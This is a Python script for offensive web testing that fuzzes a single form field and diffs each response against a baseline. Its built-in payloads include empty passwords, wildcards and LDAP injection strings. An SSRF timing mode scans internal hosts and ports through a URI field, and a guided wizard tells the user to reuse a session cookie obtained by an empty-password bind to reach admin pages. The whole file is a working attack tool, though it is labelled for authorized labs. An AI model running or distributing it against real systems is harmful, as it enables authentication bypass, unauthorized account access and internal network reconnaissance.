#!/usr/bin/env python3
"""
markdiff - web field tamper + response-diff + SSRF-timing checker.

Finds the trust / logic bugs that scanners miss: change ONE field, auto-baseline
a "normal" response, then flag any payload whose response DIFFERS - by status,
length, a new Set-Cookie, a redirect, reflection, or (for SSRF) timing band.

It is the CLI version of Burp Intruder + Comparer, plus an SSRF timing oracle,
built for auth-bypass / IDOR / value-tampering / empty-bind / internal-scan work
where signature scanners are blind.

  Authorized security testing / OSCP / HTB only. Detection only - no exploitation.

Modes:
  diff (default) - tamper a field, diff every response vs an auto baseline.
  ssrf (--ssrf)  - timing oracle: classify each payload's response time into
                   open / closed / filtered bands (scan internal hosts/ports
                   through an SSRF-able field).

Put the marker  FUZZ  where the payload goes (in --data for POST, or in -u/URL).

Examples:
  # auth-bypass hunt on an LDAP login (built-in trust payloads incl. empty pass)
  markdiff.py -u http://T/login -X POST \
      --data 'username=calde_ldap&password=FUZZ&ldapuri=ldap://172.16.0.2:389'

  # tamper a numeric id for IDOR, wordlist of ids
  markdiff.py -u 'http://T/blog/FUZZ' -X GET -w ids.txt

  # SSRF internal host scan via a controllable uri field (timing oracle)
  markdiff.py -u http://T/login -X POST --ssrf \
      --data 'username=a&password=b&ldapuri=ldap://FUZZ:389' -w hosts.txt
"""
import argparse, concurrent.futures as cf, re, statistics, sys, time
from urllib.parse import quote, urljoin

try:
    import requests
    from requests.packages.urllib3.exceptions import InsecureRequestWarning
    requests.packages.urllib3.disable_warnings(InsecureRequestWarning)
except ImportError:
    sys.exit("[!] pip install requests")

# ---- colour -----------------------------------------------------------------
NOCOL = not sys.stdout.isatty()
def c(t, code): return t if NOCOL else f"\033[{code}m{t}\033[0m"
def RED(t):  return c(t, "1;31")
def GRN(t):  return c(t, "1;32")
def YEL(t):  return c(t, "1;33")
def CYN(t):  return c(t, "1;36")
def DIM(t):  return c(t, "2")

FUZZ = "FUZZ"

# ---- built-in "trust bug" payloads -----------------------------------------
# The values a human tries by hand: empty, wildcard, privileged, boolean, edges.
BUILTIN = [
    "", " ", "*", "%00",
    "admin", "administrator", "root", "guest",
    "true", "false", "1", "0", "-1", "9999999",
    "null", "None", "undefined",
    "'", '"', "*)(uid=*))(|(uid=*", "admin)(&)",   # basic injection probes
]

def send(sess, args, payload):
    """Fire one request with payload substituted at the FUZZ marker."""
    val = quote(payload, safe="") if args.urlencode else payload
    url = args.url.replace(FUZZ, val)
    data = args.data.replace(FUZZ, val) if args.data else None
    headers = dict(h.split(":", 1) for h in args.header) if args.header else {}
    headers = {k.strip(): v.strip() for k, v in headers.items()}
    cookies = {}
    if args.cookie:
        for kv in args.cookie.split(";"):
            if "=" in kv:
                k, v = kv.split("=", 1); cookies[k.strip()] = v.strip()
    t0 = time.time()
    try:
        r = sess.request(args.method, url, data=_kv(data), headers=headers,
                         cookies=cookies, timeout=args.timeout,
                         allow_redirects=False, verify=False,
                         proxies={"http": args.proxy, "https": args.proxy} if args.proxy else None)
        dt = time.time() - t0
        setc = "; ".join(sorted(r.cookies.keys()))
        loc = r.headers.get("Location", "")
        reflected = payload != "" and len(payload) > 2 and payload in r.text
        return dict(payload=payload, code=r.status_code, size=len(r.content),
                    cookie=setc, loc=loc, refl=reflected, t=dt, err="")
    except requests.exceptions.Timeout:
        return dict(payload=payload, code=0, size=0, cookie="", loc="",
                    refl=False, t=args.timeout, err="timeout")
    except Exception as e:
        return dict(payload=payload, code=0, size=0, cookie="", loc="",
                    refl=False, t=time.time() - t0, err=type(e).__name__)

def _kv(data):
    """Turn 'a=b&c=d' body string into a dict for form-encoding (keeps &-safe)."""
    if not data:
        return None
    out = {}
    for pair in data.split("&"):
        if "=" in pair:
            k, v = pair.split("=", 1); out[k] = v
        else:
            out[pair] = ""
    return out

# ---- diff mode --------------------------------------------------------------
def run_diff(args, payloads):
    sess = requests.Session()
    base_val = args.baseline if args.baseline is not None else "wr0ng_baseline_x9y7z"
    base = send(sess, args, base_val)
    print(CYN(f"[*] baseline  val={base_val!r}  code={base['code']} size={base['size']} "
              f"cookie={base['cookie'] or '-'} loc={base['loc'] or '-'} t={base['t']:.2f}s"))
    print(DIM(f"[*] fuzzing {len(payloads)} payloads on the FUZZ marker "
              f"(len tolerance +/-{args.len_tol}b)\n"))
    hits = 0
    with cf.ThreadPoolExecutor(max_workers=args.threads) as ex:
        for r in ex.map(lambda p: send(sess, args, p), payloads):
            reasons = []
            if r["err"]:
                if args.show_all: print(DIM(f"    [err] {r['payload']!r} {r['err']}"))
                continue
            if r["code"] != base["code"]:                       reasons.append(f"code {base['code']}->{r['code']}")
            if abs(r["size"] - base["size"]) > args.len_tol:    reasons.append(f"size {base['size']}->{r['size']}")
            if r["cookie"] and r["cookie"] != base["cookie"]:   reasons.append(f"NEW-COOKIE[{r['cookie']}]")
            if r["loc"] and r["loc"] != base["loc"]:            reasons.append(f"redirect[{r['loc']}]")
            if r["refl"]:                                        reasons.append("REFLECTED")
            if reasons:
                hits += 1
                tag = RED("[HIT]") if ("NEW-COOKIE" in " ".join(reasons) or "code" in " ".join(reasons)) else YEL("[dif]")
                print(f"  {tag} {GRN(repr(r['payload']))}  ->  {' | '.join(reasons)}")
            elif args.show_all:
                print(DIM(f"    [same] {r['payload']!r} code={r['code']} size={r['size']}"))
    print()
    print(GRN(f"[+] {hits} anomaly(ies) found") if hits else
          DIM("[-] no differences from baseline - server likely re-validates this field"))
    return hits

# ---- ssrf timing mode -------------------------------------------------------
def run_ssrf(args, payloads):
    sess = requests.Session()
    rows = []
    with cf.ThreadPoolExecutor(max_workers=args.threads) as ex:
        for r in ex.map(lambda p: send(sess, args, p), payloads):
            rows.append(r)
    times = [r["t"] for r in rows if r["err"] != "timeout"]
    fast = (statistics.median(times) if times else 0.1)
    print(CYN(f"[*] SSRF timing oracle - {len(rows)} targets  (fast~{fast*1000:.0f}ms)\n"))
    for r in sorted(rows, key=lambda x: x["payload"]):
        t = r["t"]
        if r["err"] == "timeout":                      st, col = "open/hang (non-proto svc)", GRN
        elif r["code"] in (200, 301, 302) and t < fast*3: st, col = "OPEN (spoke protocol)", GRN
        elif t < 0.6:                                   st, col = "host up / port CLOSED (fast RST)", YEL
        else:                                           st, col = "down / filtered (slow)", DIM
        print(f"  {col(r['payload']):<30}  {r['code']:>3}  {t:5.2f}s  {col(st)}")
    print(DIM("\n[*] OPEN=service there · CLOSED=host up port shut · filtered=no host/dropped"))

# ---- wizard -----------------------------------------------------------------
# names/values that scream "the server might trust this from the client"
SUSPICIOUS = ("ldapuri", "uri", "url", "redirect", "next", "return", "callback",
              "file", "path", "template", "role", "isadmin", "admin", "price",
              "amount", "total", "cost", "host", "server", "target", "id",
              "userid", "user_id", "account", "dn", "ldap")
SCHEME_RE = re.compile(r"^(ldap|ldaps|http|https|file|gopher|dict|ftp)://|^//|:\d+", re.I)

def _attr(s, name):
    m = (re.search(rf'{name}\s*=\s*"([^"]*)"', s, re.I) or
         re.search(rf"{name}\s*=\s*'([^']*)'", s, re.I))
    return m.group(1) if m else ""

def parse_forms(html, base):
    forms = []
    for fm in re.finditer(r"<form\b([^>]*)>(.*?)</form>", html, re.I | re.S):
        otag, body = fm.group(1), fm.group(2)
        action = _attr(otag, "action")
        inputs = []
        for im in re.finditer(r"<(?:input|textarea|select)\b([^>]*)>", body, re.I):
            it = im.group(1)
            name = _attr(it, "name")
            if name:
                inputs.append((_attr(it, "type") or "text", name, _attr(it, "value")))
        forms.append(dict(action=urljoin(base, action) if action else base,
                          method=(_attr(otag, "method") or "GET").upper(), inputs=inputs))
    return forms

def _ask(prompt, default=""):
    try:
        a = input(CYN(f"  {prompt} ") + (DIM(f"[{default}] ") if default else "")).strip()
    except EOFError:
        a = ""
    return a or default

def _flag(name, value):
    n = name.lower()
    if any(k == n or k in n for k in SUSPICIOUS): return True
    if value and SCHEME_RE.search(value):         return True
    return False

def wizard(args):
    print(CYN("\n================ markdiff wizard ================"))
    print(DIM("  I fetch the form, point out fields the server might TRUST from you,\n"
              "  build the tamper request, run the checks, and explain the results.\n"))
    url = args.url or _ask("Target form/login URL", "http://TARGET/login")
    sess = requests.Session()
    try:
        html = sess.get(url, timeout=args.timeout, verify=False,
                        proxies={"http": args.proxy, "https": args.proxy} if args.proxy else None).text
    except Exception as e:
        print(RED(f"  [!] couldn't fetch {url}: {e}")); return
    forms = parse_forms(html, url)
    if not forms:
        print(YEL("  [!] no <form> found - drop to manual: use --data with a FUZZ marker.")); return

    # pick the form (prefer one with a password field)
    form = next((f for f in forms if any(t == "password" for t, _, _ in f["inputs"])), forms[0])
    print(GRN(f"  [+] form: {form['method']} {form['action']}"))
    print(DIM("  fields:"))
    suspicious = []
    for t, n, v in form["inputs"]:
        mark = RED("  <-- SUSPICIOUS (server may trust this)") if _flag(n, v) else ""
        if _flag(n, v): suspicious.append((n, v))
        vshow = f" = {v}" if v else ""
        print(f"    - {YEL(n):<22} ({t}){DIM(vshow)}{mark}")
    if suspicious:
        print(CYN("\n  [*] Why those matter: they're client-supplied values the server acts on."))
        for n, v in suspicious:
            if SCHEME_RE.search(v or ""):
                print(f"      - {YEL(n)}={v}  -> you can repoint this (SSRF / choose your own backend).")
            else:
                print(f"      - {YEL(n)}  -> tamper it and see if the server re-checks (IDOR / privesc / logic).")

    # decide tamper target + fixed fields
    pw = next((n for t, n, _ in form["inputs"] if t == "password"), None)
    userf = next((n for t, n, _ in form["inputs"] if n.lower() in ("username", "user", "login", "email")), None)
    tamper = _ask("Field to TAMPER (put FUZZ here)", pw or (form["inputs"][0][1] if form["inputs"] else "password"))
    fixedvals = {}
    for t, n, v in form["inputs"]:
        if n == tamper: continue
        if n == userf:
            fixedvals[n] = _ask(f"a VALID value for '{n}' (needed for empty-bind test)", v or "admin")
        else:
            fixedvals[n] = v  # keep hidden/known values (e.g. ldapuri) as-is

    data = "&".join([f"{n}=FUZZ" if n == tamper else f"{n}={fixedvals.get(n,'')}" for t, n, _ in form["inputs"]])
    print(CYN("\n  [*] Plan:"))
    print(f"    POST {form['action']}")
    print(f"    body: {data}")
    print(DIM("    -> baseline a wrong value, then try 21 trust payloads (empty, *, admin, 0/-1, ...),\n"
              "       flag any response that differs (new cookie = you're in).\n"))
    if sys.stdin.isatty(): _ask("press ENTER to run", "")

    args.url, args.method, args.data = form["action"], "POST", data
    hits = run_diff(args, BUILTIN)

    print(CYN("\n  [*] What it means:"))
    if hits:
        print(GRN("    A payload changed the server's response - most importantly a NEW-COOKIE."))
        print("    An EMPTY password that returns a session = LDAP unauthenticated-bind bypass:")
        print(DIM("      the server bound a valid user with no password and let you in. Grab that"))
        print(DIM("      cookie and browse the authed area:  curl -b 'ldapsession=...' URL/admin"))
    else:
        print(YEL("    No difference - the server re-validates this field here."))
        print(DIM("    Next: try a different field, or --ssrf mode to repoint a uri field internally,"))
        print(DIM("    or feed a real password wordlist with -w."))
    if any(SCHEME_RE.search(v or "") for _, v in suspicious):
        print(CYN("\n  [*] Bonus: a uri/scheme field is present -> try SSRF mode to scan the internal net:"))
        f = next(n for n, v in suspicious if SCHEME_RE.search(v or ""))
        print(DIM(f"      markdiff.py -u {form['action']} -X POST --ssrf -w hosts.txt \\\n"
                  f"        --data '...{f}=ldap://FUZZ:389'"))

# ---- cli --------------------------------------------------------------------
def main():
    p = argparse.ArgumentParser(prog="markdiff",
        description="Web field tamper + response-diff + SSRF-timing checker. "
                    "Put FUZZ where the payload goes.",
        formatter_class=argparse.RawDescriptionHelpFormatter, epilog=__doc__)
    p.add_argument("-u", "--url", help="target URL (may contain FUZZ)")
    p.add_argument("--wizard", action="store_true", help="guided mode: auto-detect the form, explain, run, narrate")
    p.add_argument("-X", "--method", default="POST", help="HTTP method (default POST)")
    p.add_argument("--data", help="body template, put FUZZ at the field to tamper "
                                  "e.g. 'user=admin&password=FUZZ&ldapuri=ldap://x:389'")
    p.add_argument("-w", "--wordlist", help="payload values (one per line). Omit = built-in trust payloads")
    p.add_argument("-H", "--header", action="append", default=[], help="extra header 'K: V' (repeatable)")
    p.add_argument("-b", "--cookie", help="Cookie header value, e.g. 'ldapsession=abc'")
    p.add_argument("--baseline", help="explicit baseline value (default: a junk string)")
    p.add_argument("--len-tol", type=int, default=25, help="body-size diff tolerance in bytes (default 25)")
    p.add_argument("--urlencode", action="store_true", help="URL-encode each payload")
    p.add_argument("--ssrf", action="store_true", help="SSRF timing-oracle mode (classify by response time)")
    p.add_argument("-t", "--threads", type=int, default=10)
    p.add_argument("--timeout", type=float, default=10.0)
    p.add_argument("--proxy", help="proxy e.g. http://127.0.0.1:8080 (route through Burp)")
    p.add_argument("-v", "--show-all", action="store_true", help="print every request, not just anomalies")
    args = p.parse_args()

    if args.wizard:
        wizard(args)
        return

    if not args.url:
        sys.exit("[!] -u/--url is required (or use --wizard)")
    if FUZZ not in (args.url + (args.data or "")):
        sys.exit(f"[!] no {FUZZ} marker found in --url or --data")

    if args.wordlist:
        with open(args.wordlist, encoding="utf-8", errors="replace") as f:
            payloads = [ln.rstrip("\n") for ln in f]
    else:
        payloads = BUILTIN
        print(DIM(f"[*] no wordlist - using {len(BUILTIN)} built-in trust-bug payloads"))

    (run_ssrf if args.ssrf else run_diff)(args, payloads)

if __name__ == "__main__":
    main()
